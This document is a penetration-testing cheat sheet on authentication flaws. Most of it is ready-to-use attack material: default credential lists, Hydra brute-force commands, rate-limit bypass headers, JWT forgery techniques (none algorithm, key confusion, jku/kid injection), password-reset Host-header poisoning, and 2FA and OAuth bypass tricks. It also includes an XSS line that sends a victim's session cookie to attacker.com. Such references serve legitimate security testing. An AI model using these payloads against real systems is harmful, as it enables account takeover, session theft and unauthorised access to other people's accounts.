# Authentication Vulnerabilities

## Overview

Authentication flaws allow attackers to compromise user accounts, escalate privileges, or bypass login mechanisms entirely. This covers broken authentication, session management, JWT attacks, and credential-based attacks.

## Broken Authentication

### Default Credentials

```
# Common defaults to check
admin:admin
admin:password
admin:123456
root:root
root:toor
test:test
guest:guest
user:user
administrator:administrator

# Application-specific
tomcat:tomcat (Apache Tomcat)
admin:admin (phpMyAdmin, WordPress)
sa: (SQL Server - blank password)
postgres:postgres (PostgreSQL)
admin:changeme (various)
```

### Username Enumeration

```
# Different responses for valid vs invalid usernames
- Different error messages ("Invalid username" vs "Invalid password")
- Different response times (hash computation for valid users)
- Different HTTP status codes
- Different response sizes
- Account lockout messages (confirms valid username)

# Common username wordlists
/usr/share/seclists/Usernames/top-usernames-shortlist.txt
/usr/share/seclists/Usernames/Names/names.txt
```

### Password Brute Force

```bash
# Hydra
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"

# With proxy
hydra -l admin -P wordlist.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect" -t 4

# Basic Auth
hydra -l admin -P wordlist.txt target.com http-get /admin
```

### Rate Limiting Bypass

```
# IP rotation headers
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
True-Client-IP: 127.0.0.1

# Per-request IP rotation
X-Forwarded-For: 1.2.3.4  (increment for each request)

# Case variation in username
admin / Admin / ADMIN / aDmin

# Adding null bytes or spaces
admin%00 / admin%20 / admin+

# Using array parameter
username[]=admin&password[]=password
```

## Session Management

### Session Fixation

1. Attacker obtains a valid session ID (e.g., by visiting the login page)
2. Attacker tricks victim into using that session ID
3. Victim authenticates, session is now authenticated
4. Attacker uses the fixed session ID

```
# Session ID in URL
https://target.com/login?JSESSIONID=attacker-controlled-session

# Session ID via cookie injection (XSS or subdomain)
document.cookie="PHPSESSID=attacker-session-id"
```

**Check:** Does the session ID change after login? If not, session fixation is possible.

### Session Hijacking

```
# Via XSS
<script>new Image().src="https://attacker.com/?c="+document.cookie</script>

# Via network sniffing (if no HTTPS)
# Via predictable session IDs
```

### Insecure Session Configuration

Check for:
- `Secure` flag missing (cookie sent over HTTP)
- `HttpOnly` flag missing (accessible via JavaScript)
- `SameSite` attribute missing (CSRF risk)
- Long session expiration
- Session not invalidated on logout
- Session not invalidated on password change

## JWT (JSON Web Token) Attacks

### JWT Structure

```
HEADER.PAYLOAD.SIGNATURE
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiam9obiJ9.SIGNATURE

# Decode (base64url)
Header:  {"alg":"HS256","typ":"JWT"}
Payload: {"user":"john","role":"user","exp":1700000000}
```

### None Algorithm Attack

Change the algorithm to "none" and remove the signature:

```python
# Original
{"alg":"HS256","typ":"JWT"}

# Modified
{"alg":"none","typ":"JWT"}

# Variations
{"alg":"None"}
{"alg":"NONE"}
{"alg":"nOnE"}
```

```
# Resulting JWT (no signature, keep trailing dot)
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiYWRtaW4ifQ.
```

### Algorithm Confusion (RS256 to HS256)

If the server uses RS256 (asymmetric), switch to HS256 (symmetric) and sign with the public key:

```python
import jwt
# Get the server's public key
public_key = open('public.pem').read()

# Sign with public key using HS256
token = jwt.encode(
    {"user": "admin", "role": "admin"},
    public_key,
    algorithm="HS256"
)
```

### Secret Key Brute Force

```bash
# Using hashcat
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# Using jwt_tool
python3 jwt_tool.py <JWT> -C -d wordlist.txt

# Common weak secrets
secret
password
123456
your-256-bit-secret
key
```

### JWT Key Injection (jwk / jku / kid)

```json
// jwk header injection - embed attacker's key
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "n": "attacker-modulus",
    "e": "AQAB"
  }
}

// jku header injection - point to attacker's JWKS
{
  "alg": "RS256",
  "jku": "https://attacker.com/.well-known/jwks.json"
}

// kid path traversal
{
  "alg": "HS256",
  "kid": "../../dev/null"
}
// Sign with empty string (content of /dev/null)

// kid SQL injection
{
  "alg": "HS256",
  "kid": "key1' UNION SELECT 'attacker-secret' -- "
}
```

### JWT Payload Manipulation

```json
// Role escalation
{"user":"attacker","role":"admin"}

// User impersonation
{"sub":"admin","user_id":1}

// Expiration bypass
{"exp":99999999999}
```

## Password Reset Flaws

### Token Manipulation

```
# Predictable reset tokens
# Token reuse (token not invalidated after use)
# Token not tied to specific user
# Token leakage in Referer header
# Token leakage in URL (GET request)

# Host header injection for reset link poisoning
POST /forgot-password HTTP/1.1
Host: attacker.com
...
email=victim@target.com
# Reset link sent to victim contains attacker.com domain
```

### Password Reset Poisoning

```http
# Host header manipulation
POST /reset HTTP/1.1
Host: attacker.com

# X-Forwarded-Host
POST /reset HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com

# Multiple Host headers
POST /reset HTTP/1.1
Host: target.com
Host: attacker.com
```

### Flawed Reset Logic

```
# Change email in reset request
POST /reset
token=valid-token&email=attacker@evil.com&new_password=hacked

# Missing token validation
POST /reset
email=victim@target.com&new_password=hacked

# Parameter pollution
POST /reset
email=victim@target.com&email=attacker@evil.com
```

## 2FA/MFA Bypass

### Direct Access

```
# Skip 2FA page by navigating directly to authenticated page
/login -> /2fa -> /dashboard
# Try going directly to /dashboard after step 1
```

### Response Manipulation

```
# Change response status code from 403 to 200
# Change response body from {"success":false} to {"success":true}
# Remove error field from JSON response
```

### Brute Force OTP

```
# 4-digit OTP: 10,000 combinations
# 6-digit OTP: 1,000,000 combinations
# Check for rate limiting and lockout

# Race condition: send multiple OTP attempts simultaneously
```

### Backup Code Abuse

```
# Brute force backup codes (often 8-digit numeric)
# Check if backup codes are predictable
# Check if backup codes are reusable
```

### 2FA Code Reuse

```
# Use the same valid 2FA code multiple times
# Use a previously valid code after it should have expired
# Check time window (TOTP codes valid for 30-60 seconds, some accept +/- 1 window)
```

## OAuth Misconfiguration

```
# Open redirect in redirect_uri
?redirect_uri=https://target.com.attacker.com/callback
?redirect_uri=https://target.com/callback/../../../attacker-path
?redirect_uri=https://target.com@attacker.com/

# Missing state parameter (CSRF)
# Token leakage via Referer header
# Scope escalation
```

## Detection Methodology

1. Test for username enumeration (error messages, response times)
2. Check for default credentials
3. Test password brute force and rate limiting
4. Inspect session management (cookie flags, session fixation, logout behavior)
5. If JWT is used: test none algorithm, key confusion, secret brute force, claim tampering
6. Test password reset flow for poisoning and token flaws
7. If 2FA exists: test bypass methods (direct access, brute force, response manipulation)
8. Check OAuth flows for open redirect and state parameter

## Tools

- **Hydra**: Network login brute forcer
- **jwt_tool**: JWT testing and exploitation
- **Burp Suite**: Session handling, Intruder for brute force
- **Hashcat**: JWT secret brute force (mode 16500)
- **ffuf**: Fast web fuzzer for brute force
- **CeWL**: Custom wordlist generator from target site
